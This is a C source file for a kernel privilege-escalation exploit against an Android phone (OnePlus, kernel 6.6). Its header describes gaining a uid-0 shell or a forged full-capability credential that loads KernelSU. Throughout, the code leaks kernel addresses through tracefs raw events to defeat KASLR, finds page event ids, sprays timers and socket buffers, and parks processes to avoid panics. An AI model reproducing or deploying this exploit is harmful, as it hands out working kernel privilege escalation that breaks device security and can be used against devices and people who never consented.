/*
 * CVE-2026-98260 - posix cpu timers: uid-0 shell + KernelSU late-load
 * Target : OnePlus PKX110 (SM8650 / sun), Android 17
 * Kernel : 6.6.118-android15-8-g9bc34d5b0c79-abogki537459655-4k
 * SELinux: Enforcing
 * Patches: absent
 * Mitig. : KASLR=on SMEP=on SMAP=on PAN=on; KASAN compiled but disabled
 *
 * Adapted from woshigenm/CVE-2026-98260 (MIT) and the other 98260 ports.
 * The trigger, slab layout and offsets are the same; the do_timer_create
 * call site and the tracefs event ids are per-build and are re-derived here.
 *
 * Two endgames:
 *
 *   default / shell / verify
 *     One zero write to the child's real cred clears uid/gid.  The child
 *     calls setuid(0) and execs sh -> uid 0 in u:r:shell:s0.  This is a
 *     shell-domain root with only the bounding-set capabilities.
 *
 *   fake
 *     Point task->cred at a fake full-capability cred in the reclaimed
 *     order-1 page, then fix uid/gid.  The child forks a worker; fork's
 *     prepare_creds() normalizes cred/real_cred and allocates a real SELinux
 *     blob.  The worker execs ksud late-load, which resolves the installed
 *     manager's libksud.so and loads the matching android15-6.6 module.
 *     The parent parks with its socket buffers holding the fake cred page.
 *
 * The trigger leaves a stale timerqueue node; every failed plant parks
 * without reaping (a reaped uncontrolled node panics this kernel).  Reboot
 * is the only cleanup.  Event ids and the linear-map base are discovered at
 * runtime; the tracefs metadata files are not readable from the shell domain.
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdarg.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <fcntl.h>
#include <poll.h>
#include <sched.h>
#include <signal.h>
#include <stdint.h>
#include <stdatomic.h>
#include <time.h>
#include <pthread.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <sys/wait.h>
#include <sys/prctl.h>
#include <sys/resource.h>
#include <sys/stat.h>
#include <sys/utsname.h>

#include "posix_timer_internal.h"

static struct ptimer_state state = {
    .ready_w = -1, .ack_r = -1, .tid_w = -1,
    .timer_go_r = -1, .timer_go_w = -1,
    .cpu = CPU_TRIG,
    .rawfd = {-1, -1, -1, -1, -1, -1, -1, -1},
};

struct ptimer_state *ptimer_state(void)
{
    return &state;
}

void ptimer_slab_usage(const char *tag)
{
    FILE *f = fopen("/proc/slabinfo", "r");
    char line[256];

    if (!f)
        return;
    while (fgets(line, sizeof(line), f))
    {
        unsigned active = 0, total = 0;

        if (strncmp(line, "posix_timers_cache", 18))
            continue;
        if (sscanf(line, "posix_timers_cache %u %u", &active, &total) == 2)
            ptimer_logf("[slab] %s active=%u total=%u\n", tag, active, total);
        break;
    }
    fclose(f);
}

void ptimer_logf(const char *fmt, ...)
{
    va_list ap;

    va_start(ap, fmt);
    vprintf(fmt, ap);
    va_end(ap);
    (void)fsync(STDOUT_FILENO);
}

static int wr(const char *p, const char *s)
{
    int fd = open(p, O_WRONLY);
    if (fd < 0)
        return -1;
    ssize_t r = write(fd, s, strlen(s));
    close(fd);
    return r < 0 ? -1 : 0;
}
void ptimer_pin(int cpu)
{
    cpu_set_t set;
    CPU_ZERO(&set);
    CPU_SET(cpu, &set);
    sched_setaffinity(0, sizeof(set), &set);
}
unsigned ptimer_u32(const unsigned char *b, size_t o)
{
    unsigned v;
    memcpy(&v, b + o, 4);
    return v;
}
unsigned long long ptimer_u64(const unsigned char *b, size_t o)
{
    unsigned long long v;
    memcpy(&v, b + o, 8);
    return v;
}

static void enable_events(void)
{
    static const char *evs[] = {
        "enable_event:kmem:kmem_cache_alloc\n",
        "enable_event:kmem:mm_page_free\n",
        "enable_event:kmem:mm_page_alloc\n",
    };
    for (unsigned i = 0; i < sizeof(evs) / sizeof(evs[0]); i++)
        wr(TR "/events/kmem/rss_stat/trigger", evs[i]);
}

static void drain_cpu(int cpu)
{
    unsigned char tmp[65536];
    char path[128];
    snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
    int fd = open(path, O_RDONLY | O_NONBLOCK);
    if (fd < 0)
        return;
    while (read(fd, tmp, sizeof(tmp)) > 0)
        ;
    close(fd);
}
void ptimer_trace_start(void)
{
    wr(TR "/tracing_on", "0");
    wr(TR "/trace", "\n");
    drain_cpu(ptimer_state()->cpu);
    wr(TR "/tracing_on", "1");
}
void ptimer_trace_stop(void) { wr(TR "/tracing_on", "0"); }

long ptimer_read_cpu(int cpu, unsigned char *buf, size_t cap)
{
    char path[128];
    size_t tot = 0;
    snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
    int fd = open(path, O_RDONLY | O_NONBLOCK);
    if (fd < 0)
        return -1;
    while (tot < cap)
    {
        ssize_t r = read(fd, buf + tot, cap - tot);
        if (r <= 0)
            break;
        tot += (size_t)r;
    }
    close(fd);
    return (long)tot;
}

int ptimer_is_kernel_ptr(unsigned long long v)
{
    return (v >> 48) == 0xffffULL;
}

/*
 * Raw ftrace field layout (per-boot ids have no readable metadata):
 *   kmem_cache_alloc: [i-4] pid, [i] site, [i+8] ptr, [i+16] req, [i+24] alloc
 *   mm_page_alloc/free: [i-8] type, [i-4] pid, [i] pfn, [i+8] order
 */
int ptimer_scan_timer_allocs(const unsigned char *b, size_t n, int pid,
                             unsigned long long *out, int max,
                             unsigned long long *first_site)
{
    int cnt = 0;

    for (size_t i = 8; i + 32 <= n; i += 4)
    {
        unsigned long long site, ptr;

        if (ptimer_u32(b, i - 4) != (unsigned)pid)
            continue;
        site = ptimer_u64(b, i);
        if ((site & 0x1fffffULL) != ptimer_state()->timer_site_low21)
            continue;
        ptr = ptimer_u64(b, i + 8);
        if (ptimer_u64(b, i + 16) != ptimer_state()->timer_alloc_size ||
            ptimer_u64(b, i + 24) != ptimer_state()->timer_alloc_size || !ptimer_is_kernel_ptr(ptr))
            continue;
        if (!cnt && first_site)
            *first_site = site;
        if (cnt < max)
            out[cnt++] = ptr;
    }
    return cnt;
}

int ptimer_scan_page_free(const unsigned char *b, size_t n,
                          unsigned long long pfn)
{
    for (size_t i = 16; i + 12 <= n; i += 4)
    {
        if (ptimer_u64(b, i) != pfn || (int)ptimer_u32(b, i + 8) != 1)
            continue;
        if ((ptimer_u32(b, i - 8) & 0xffff) == ptimer_state()->t_page_free)
            return 1;
    }
    return 0;
}

struct page_pair
{
    unsigned long long pfn;
    unsigned alloc_type, free_type, hits;
};

/*
 * Page event ids are assigned at boot and the tracefs metadata is root-only.
 * Allocate/free anonymous pages and pair the same pfn: first alloc, then free.
 */
static int discover_page_types(unsigned char *raw)
{
    struct page_pair pairs[2048];
    int np = 0, me = getpid();
    size_t len = 1024 * PAGE;
    unsigned char *m;
    long n;

    ptimer_trace_stop();
    wr(TR "/trace", "\n");
    for (int c = 0; c < 8; c++)
        drain_cpu(c);
    ptimer_trace_start();
    m = mmap(NULL, len, PROT_READ | PROT_WRITE,
             MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (m == MAP_FAILED)
    {
        ptimer_trace_stop();
        return -1;
    }
    for (size_t i = 0; i < len; i += PAGE)
        m[i] = 1;
    munmap(m, len);
    usleep(30000);
    ptimer_trace_stop();

    n = ptimer_read_cpu(ptimer_state()->cpu, raw, 32u << 20);
    if (n <= 0)
        return -1;
    for (size_t i = 16; i + 12 <= (size_t)n; i += 4)
    {
        unsigned long long pfn = ptimer_u64(raw, i);
        unsigned order, type;

        if (pfn >= (1ULL << 26))
            continue;
        order = ptimer_u32(raw, i + 8);
        if (order > 10)
            continue;
        if (ptimer_u32(raw, i - 4) != (unsigned)me)
            continue;
        type = ptimer_u32(raw, i - 8) & 0xffff;
        if (!type || type > 1024)
            continue;
        for (int k = 0; k < np; k++)
        {
            if (pairs[k].pfn == pfn)
            {
                if (!pairs[k].alloc_type)
                    pairs[k].alloc_type = type;
                else if (!pairs[k].free_type)
                    pairs[k].free_type = type;
                pairs[k].hits++;
                goto next;
            }
        }
        if (np < 2048)
        {
            pairs[np].pfn = pfn;
            pairs[np].alloc_type = type;
            pairs[np].hits = 1;
            np++;
        }
    next:;
    }

    {
        struct page_pair *best = NULL;

        for (int k = 0; k < np; k++)
            if (pairs[k].alloc_type && pairs[k].free_type &&
                pairs[k].alloc_type != pairs[k].free_type &&
                (!best || pairs[k].hits > best->hits))
                best = &pairs[k];
        if (!best)
        {
            ptimer_logf("[-] page event ids not found (records=%zu pairs=%d)\n",
                 (size_t)n, np);
            return -1;
        }
        ptimer_state()->t_page_alloc = best->alloc_type;
        ptimer_state()->t_page_free = best->free_type;
    }
    ptimer_logf("[ids] page_alloc=%u page_free=%u pairs=%d\n",
         ptimer_state()->t_page_alloc, ptimer_state()->t_page_free, np);
    return 0;
}

/*
 * Vote the linear-map base from the target's timer slabs and same-PID order-1
 * page_alloc pfns.  Partial-slab pairings are noise; the true base wins by
 * roughly one vote per slab.
 */
struct base_slot
{
    unsigned long long key;
    int cnt;
};

unsigned long long ptimer_plant_base(const unsigned char *b, size_t n, int pid,
                                     const unsigned long long *ptrs, int nrec,
                                     int *out_slabs, int *out_pfns)
{
    enum
    {
        MAXS = 256,
        MAXP = 512,
        HBITS = 16,
        HSIZE = 1 << HBITS
    };
    unsigned long long slabs[MAXS], pfns[MAXP];
    struct base_slot *tab = calloc(HSIZE, sizeof(*tab));
    int ns = 0, np = 0;
    unsigned long long best_base = 0, best_cnt = 0;

    if (!tab)
        return 0;
    memset(tab, 0, HSIZE * sizeof(*tab));
    for (int i = 0; i < nrec && ns < MAXS; i++)
    {
        unsigned long long s = ptrs[i] & ~0x1fffULL;
        int dup = 0;

        for (int j = 0; j < ns; j++)
            if (slabs[j] == s)
            {
                dup = 1;
                break;
            }
        if (!dup)
            slabs[ns++] = s;
    }
    for (size_t i = 16; i + 12 <= n && np < MAXP; i += 4)
    {
        unsigned long long pfn = ptimer_u64(b, i);
        int dup = 0;

        if (pfn >= (1ULL << 26) || (int)ptimer_u32(b, i + 8) != 1 ||
            ptimer_u32(b, i - 4) != (unsigned)pid ||
            (ptimer_u32(b, i - 8) & 0xffff) != ptimer_state()->t_page_alloc)
            continue;
        for (int j = 0; j < np; j++)
            if (pfns[j] == pfn)
            {
                dup = 1;
                break;
            }
        if (!dup)
            pfns[np++] = pfn;
    }
    for (int i = 0; i < ns; i++)
    {
        for (int j = 0; j < np; j++)
        {
            unsigned long long base = slabs[i] - (pfns[j] << 12);
            unsigned h = (unsigned)((base >> 12) * 2654435761u) &
                         (HSIZE - 1);

            for (int k = 0; k < 64; k++, h = (h + 1) & (HSIZE - 1))
            {
                if (!tab[h].key)
                {
                    tab[h].key = base;
                    tab[h].cnt = 1;
                    break;
                }
                if (tab[h].key == base)
                {
                    tab[h].cnt++;
                    break;
                }
            }
        }
    }
    for (int i = 0; i < HSIZE; i++)
        if (tab[i].key && (unsigned long long)tab[i].cnt > best_cnt)
        {
            best_cnt = (unsigned long long)tab[i].cnt;
            best_base = tab[i].key;
        }
    *out_slabs = ns;
    *out_pfns = np;
    free(tab);
    return best_cnt >= 8 ? best_base : 0;
}

static unsigned long long calibrate_base(unsigned char *raw)
{
    unsigned long long hist[64] = {0}, hcnt[64] = {0};
    unsigned long long recent[64];
    unsigned long long ptrs[512];
    int hc = 0, rn = 0, made = 0, me = getpid();
    long n;

    ptimer_trace_start();
    for (int i = 0; i < 512; i++)
    {
        struct sigevent ev;
        timer_t t;

        memset(&ev, 0, sizeof(ev));
        ev.sigev_notify = SIGEV_NONE;
        if (timer_create(CLOCK_MONOTONIC, &ev, &t))
            break;
        made++;
    }
    usleep(3000);
    ptimer_trace_stop();
    n = ptimer_read_cpu(ptimer_state()->cpu, raw, 32u << 20);
    if (n <= 0)
        return 0;

    {
        unsigned long long site0 = 0;
        int c = ptimer_scan_timer_allocs(raw, (size_t)n, me, ptrs, 512, &site0);
        if (site0 && ptimer_state()->site_static)
            ptimer_state()->slide = site0 - ptimer_state()->site_static;

        for (size_t i = 16; i + 12 <= (size_t)n; i += 4)
        {
            unsigned long long pfn = ptimer_u64(raw, i);

            if (pfn >= (1ULL << 26) || (int)ptimer_u32(raw, i + 8) != 1 ||
                ptimer_u32(raw, i - 4) != (unsigned)me ||
                (ptimer_u32(raw, i - 8) & 0xffff) != ptimer_state()->t_page_alloc)
                continue;
            if (rn == 64)
                memmove(recent, recent + 1, 63 * sizeof(recent[0])), rn--;
            recent[rn++] = pfn;
        }
        for (int i = 0; i < c; i++)
        {
            unsigned long long slab = ptrs[i] & ~0x1fffULL;

            for (int j = 0; j < rn; j++)
            {
                unsigned long long base = slab - (recent[j] << 12);
                int f = 0;

                for (int k = 0; k < hc; k++)
                    if (hist[k] == base)
                    {
                        hcnt[k]++;
                        f = 1;
                        break;
                    }
                if (!f && hc < 64)
                {
                    hist[hc] = base;
                    hcnt[hc] = 1;
                    hc++;
                }
            }
        }
    }
    {
        unsigned long long best = 0, bestc = 0;

        for (int k = 0; k < hc; k++)
            if (hcnt[k] > bestc)
            {
                bestc = hcnt[k];
                best = hist[k];
            }
        ptimer_logf("[base] made=%d best=%#llx count=%llu\n", made, best, bestc);
        return bestc >= 4 ? best : 0;
    }
}

static void kick_rss(void)
{
    size_t n = (size_t)32 << 20;
    char *p = mmap(NULL, n, PROT_READ | PROT_WRITE,
                   MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);

    if (p == MAP_FAILED)
        return;
    for (size_t i = 0; i < n; i += PAGE)
        p[i] = 1;
    munmap(p, n);
}

static void prefill_timers(int n)
{
    struct sigevent ev;

    ptimer_state()->prefill = calloc((size_t)n, sizeof(*ptimer_state()->prefill));
    if (!ptimer_state()->prefill)
        return;
    memset(&ev, 0, sizeof(ev));
    ev.sigev_notify = SIGEV_NONE;
    for (int i = 0; i < n; i++)
    {
        if (timer_create(CLOCK_MONOTONIC, &ev, &ptimer_state()->prefill[i]))
            break;
    }
}

static void park_forever(const char *why)
{
    static const int sigs[] = {SIGHUP, SIGINT, SIGQUIT, SIGTERM, SIGPIPE};

    ptimer_logf("[!] %s -- parking without reap (zombie held)\n", why);
    fflush(stdout);
    /*
     * Ignore terminal/hangup signals before parking so the process can be
     * run in the foreground (logs stream to the terminal) and safely
     * detached with Ctrl-C / a closed adb shell.  Killing a parked process
     * lets init reap the stale node and can panic, so these must not land.
     */
    for (size_t i = 0; i < sizeof(sigs) / sizeof(sigs[0]); i++)
        signal(sigs[i], SIG_IGN);
    ptimer_logf("[i] terminal signals ignored; safe to close this terminal now\n");
    for (;;)
        pause();
}

static int read_panic_on_warn(void)
{
    FILE *f = fopen("/proc/sys/kernel/panic_on_warn", "r");
    int value = -1;

    if (f)
    {
        if (fscanf(f, "%d", &value) != 1)
            value = -1;
        fclose(f);
    }
    ptimer_logf("[ksu] panic_on_warn=%d\n", value);
    return value;
}

static void ensure_pool(void)
{
    int snd = 16 << 20;

    if (ptimer_state()->pool_n)
        return;
    for (int i = 0; i < SPRAY_SOCKS; i++)
    {
        if (socketpair(AF_UNIX, SOCK_STREAM, 0, ptimer_state()->pool[i]))
            break;
        setsockopt(ptimer_state()->pool[i][0], SOL_SOCKET, SO_SNDBUF, &snd, sizeof(snd));
        setsockopt(ptimer_state()->pool[i][1], SOL_SOCKET, SO_RCVBUF, &snd, sizeof(snd));
        ptimer_state()->pool_n++;
    }
    if (!ptimer_state()->pool_n)
        park_forever("no spray sockets");
}

static void ensure_raw(void)
{
    for (int cpu = 0; cpu < 8; cpu++)
    {
        char path[128];

        if (ptimer_state()->rawfd[cpu] >= 0)
            continue;
        snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
        ptimer_state()->rawfd[cpu] = open(path, O_RDONLY | O_NONBLOCK);
    }
}

long ptimer_read_fd(int fd, unsigned char *buf, size_t cap)
{
    size_t tot = 0;

    if (fd < 0)
        return 0;
    while (tot < cap)
    {
        ssize_t r = read(fd, buf + tot, cap - tot);

        if (r <= 0)
            break;
        tot += (size_t)r;
    }
    return (long)tot;
}

/*
 * A page_alloc for the victim pfn is only a hit if one of our spray threads
 * performed it.  A system allocation can take the freed page first; reaping
 * that node would treat the system page contents as an rb_node and panic.
 */
int ptimer_scan_page_alloc_ours(const unsigned char *b, size_t n,
                                unsigned long long pfn)
{
    for (size_t i = 16; i + 12 <= n; i += 4)
    {
        int pid;

        if (ptimer_u64(b, i) != pfn || (int)ptimer_u32(b, i + 8) != 1)
            continue;
        if ((ptimer_u32(b, i - 8) & 0xffff) != ptimer_state()->t_page_alloc)
            continue;
        pid = (int)ptimer_u32(b, i - 4);
        for (int j = 0; j < SPRAY_THREADS; j++)
            if (pid == atomic_load(&ptimer_state()->spray_tids[j]))
                return 1;
    }
    return 0;
}

void ptimer_apply_config(const struct ptimer_config *config)
{
    ptimer_state()->timer_site_low21 = config->timer_site_low21;
    ptimer_state()->site_static = config->timer_site_static;
    ptimer_state()->timer_alloc_size = config->timer_alloc_size;
    ptimer_state()->cred_req_size = config->cred_req_size;
    ptimer_state()->cred_alloc_size = config->cred_alloc_size;
    ptimer_state()->task_alloc_size = config->task_alloc_size;
    ptimer_state()->copy_process_low21 = config->copy_process_low21;
    ptimer_state()->cfg_slide = config->slide;
    ptimer_state()->image_base = config->image_base;
    ptimer_state()->root_user_off = config->root_user_off;
    ptimer_state()->init_user_ns_off = config->init_user_ns_off;
    ptimer_state()->init_ucounts_off = config->init_ucounts_off;
    ptimer_state()->init_groups_off = config->init_groups_off;
    ptimer_state()->fullcap = config->fullcap;
    ptimer_state()->cpu = config->cpu;
}

int ptimer_ready(void)
{
    return ptimer_state()->setup_done ? 1 : 0;
}

int ptimer_setup(const struct ptimer_config *config)
{
    struct rlimit rl;

    ptimer_apply_config(config);
    if (ptimer_state()->setup_done) return 0;
    setvbuf(stdout, NULL, _IONBF, 0);
    if (!getrlimit(RLIMIT_NOFILE, &rl)) {
        rl.rlim_cur = rl.rlim_max;
        if (rl.rlim_cur > 65536)
            rl.rlim_cur = 65536;
        (void)setrlimit(RLIMIT_NOFILE, &rl);
    }
    ptimer_pin(ptimer_state()->cpu);
    ptimer_logf("[+] ptimer setup pid=%d cpu=%d\n", getpid(), ptimer_state()->cpu);
    enable_events();
    kick_rss();
    usleep(50000);
    if (!ptimer_state()->raw) {
        ptimer_state()->raw = malloc(48u << 20);
        if (!ptimer_state()->raw) {
            ptimer_logf("[-] ptimer raw buffer allocation failed\n");
            return -1;
        }
    }
    if (discover_page_types(ptimer_state()->raw) != 0) {
        ptimer_logf("[-] ptimer page ids discovery failed\n");
        return -1;
    }
    if (!calibrate_base(ptimer_state()->raw)) {
        ptimer_logf("[-] ptimer base calibration failed\n");
        return -1;
    }
    prefill_timers(PREFILL_TIMERS);
    ensure_pool();
    ensure_raw();
    ptimer_state()->setup_done = 1;
    ptimer_logf("[+] ptimer setup complete base=%#llx slide=%#llx\n", ptimer_state()->base, ptimer_state()->slide);
    return 0;
}
